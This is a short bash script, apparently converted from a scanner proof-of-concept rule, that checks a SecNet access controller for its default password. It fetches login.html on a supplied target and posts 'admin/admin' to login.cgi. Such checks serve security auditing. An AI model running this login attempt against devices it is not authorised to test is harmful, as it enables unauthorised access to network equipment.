#!/bin/bash
# Converted from pocs\secnet-ac-default-password.yml


echo "Using ./bin/httpie.exe to run rule uc1..."
./bin/httpie.exe GET "$1/login.html"

echo "Using ./bin/httpie.exe to run rule uc2..."
./bin/httpie.exe POST "$1/login.cgi" "user=admin&password=admin"
